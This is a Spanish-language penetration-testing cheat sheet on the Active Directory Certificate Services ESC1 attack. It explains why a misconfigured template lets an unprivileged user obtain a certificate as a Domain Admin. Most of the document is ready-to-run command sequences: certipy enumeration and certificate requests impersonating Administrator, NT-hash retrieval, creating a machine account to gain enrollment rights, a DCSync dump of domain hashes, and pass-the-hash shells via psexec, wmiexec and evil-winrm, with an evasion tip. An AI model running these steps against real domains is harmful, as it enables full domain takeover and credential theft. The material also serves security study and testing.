# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC1 

# ESC1 - Misconfigured Certificate Template (Enrollee Supplies Subject)
## ¿Por qué funciona?

* La CA **no valida** que el SAN que mandamos corresponda a quien hace la petición → solo revisa que tengamos **Enrollment Rights** sobre el template
* El DC (KDC) **confía** en cualquier certificado firmado por una CA del **NTAuth Store** → identifica al usuario por el **UPN/SID** dentro del certificado, no por quién lo pidió
* Si el certificado tiene **EKU de autenticación**, el DC lo acepta en **PKINIT** → entrega un TGT + NT hash de la víctima
* Sin **Manager Approval** ni **Authorized Signatures** → nadie revisa la petición, la CA firma automáticamente

! Resultado → un usuario sin privilegios obtiene un certificado válido como Domain Admin
! El certificado sigue siendo válido aunque la víctima cambie su contraseña (persistencia hasta que expire o se revoque)

---

El template permite que quien solicita el certificado defina el **Subject Alternative Name (SAN)**. Si un usuario puede hacer enrollment en él y el certificado sirve para autenticación, puede pedir un certificado **a nombre de cualquier usuario** (incluido un Domain Admin) y autenticarse como él.

Requisitos (todos deben cumplirse):
* **Enrollment Rights** → un grupo al que pertenecemos (ej. `Domain Users`, `Domain Computers`)
* **Enrollee Supplies Subject** → `True` (flag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`)
* **EKU de autenticación** → `Client Authentication`, `PKINIT Client Auth`, `Smart Card Logon` o `Any Purpose`
* **Requires Manager Approval** → `False`
* **Authorized Signatures Required** → `0`
* **Enabled** → `True` (publicado en una CA)

## Enumeración General 

```bash
# Sincronizar el reloj con el DC
❯ sudo timedatectl set-ntp off 
❯ sudo ntpdate -u IP_DC
```

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u user@domain.local -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)

# En el comando Find se obtiene algo similar 
NOTA:
	[*] Checking web enrollment for CA 'Orion-CA' @ 'COMET.orion.local'

Donde:
	Certificate Authorities
	    CA Name     : Orion-CA            → -ca
	    DNS Name    : COMET.orion.local   → -target

Paso 0:
# Obtener el SID
❯ certipy-ad account -u user@domain.local -p 'P@$$w0rd123!' -dc-ip IP_DC -user administrator read
```

## ESC 1 - Forma1: Directa 

```bash
Paso 1:
# Solicitar un certificado como Administrador 
❯ certipy-ad req -u user@domain.local -p 'P@$$w0rd123!' -dc-ip IP_DC -ca 'CA_Name' -template 'Template_Name' -upn 'Administrator@domain.local' -target DNS_Name -sid S-1-5-21-3027606997-1889842464-4088886496-500

	# ca = Certificate Authority (CA)
	# template = Nombre de la plantilla vulnerable 
	# upn = Es la identidad que quieres que represente el certificado. En este caso el usuario administrator

NOTA:
	- Se obtiene un archivo llamado 'administrator.pfx'

Paso 2:
# Autenticarse usando el certificado obteniendo un TGT para obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -domain domain.local -dc-ip IP_DC

Paso 3:
# Conectarse al server como Administrator 
❯ impacket-wmiexec -hashes LM:NThash administrator@IP_DC
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator -H NThash


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```

## ESC 1 - Forma 2: Desde un grupo 

```bash 
# Si enumerando el certificado se tiene:

# Donde la enumeración muestra:
ESC1: Enrollee supplies subject and template allows client authentication

# Significa:
- Enrollee Supplies Subject = True
- Client Authentication = True
- Manager Approval = False

# ¿Quién puede solicitarlo?
User Enrollable Principals: DOMAIN.CORP\Domain Computers

# Significa:
- Las cuentas de computadora pertenecientes a "Domain Computers"
  pueden solicitar/enrollar este certificado.

# Si mi usuario no tiene Enrollment Rights:
- Revisar si puedo crear una cuenta de computadora (MAQ).
- La nueva cuenta Computer$ pertenecerá a Domain Computers.
- Esa cuenta podrá solicitar el certificado.
```

```bash 
Paso 1:
# Saber cuántas cuentas de computadora puede crear un usuario normal del dominio
❯ nxc ldap IP_DC -u user -p 'P@$$w0rd123!' -M maq 
```

```bash 
Paso 2:
# Crear una cuenta de computadora 
❯ impacket-addcomputer domain.corp/user:'P@$$w0rd123!' -dc-ip IP_DC -computer-name 'Computer1' -computer-pass 'C0mput3r123!'

	# computer-name = Nombre del objeto computador a crear
	# computer-pass = Contraseña del objeto computador 

# Si muestra el siguiente error: [-] rpc_s_access_denied, se soluciona con el siguiente comando: 
❯ impacket-addcomputer domain.corp/user:'P@$$w0rd123!' -dc-ip IP_DC -computer-name 'Computer1' -computer-pass 'C0mput3r123!' -method LDAPS
	# -method LDAP   # Otra alternativa 


NOTA:
	- El comando agregará el símbolo '$' al final y quedará: 'Computer1$'
```

```bash 
# Solicitar el certificado de autenticación 

Paso 3:
❯ certipy-ad req -u 'Computer1$' -p 'C0mput3r123!' -dc-ip IP_DC -ca CA_NAME -template 'Template_Name' -upn 'Administrator@domain.corp' -sid <Target_User_SID>

	# upn = Usuario a impersonar 
	# sid = Requerido si hay un SID mismatch error (SID Del usuario a impersonar 'Administrator')
	# Ejemplo del SID:
		S-1-5-21-1496966362-3320961333-4044918980-500
		
	# -dns (OPCIONAL) = Es la IP del DC 
	# -target (OPCIONAL) = Es el dominio 


TIP: Para obtener los SID
	- Se puede ver en BloodHound 'Object ID'
	- Con el siguiente comandos:
# Filtrar por usuarios en específico para obtener los RIDs
❯ impacket-lookupsid domain.local/user:'P@$$w0rd123!'@IP_DC | grep -i "bradley\|beverly\|bernard" 
```

```bash 
Paso 4:
# Autenticación vía PFX
❯ certipy-ad auth -pfx 'administrator.pfx' -dc-ip IP_DC
```

```bash
Paso 5:
# Mirar si se puede ingresar con ese hash 
❯ nxc smb IP_DC -u administrator -H be4bf3131851aee9a424c58e02879f6e
❯ nxc smb IP_DC -u administrator -H be4bf3131851aee9a424c58e02879f6e --ntds    # DCSync 
❯ nxc winrm IP_DC -u administrator -H be4bf3131851aee9a424c58e02879f6e
 
Paso 6:
# Conectarse al server 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator 


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```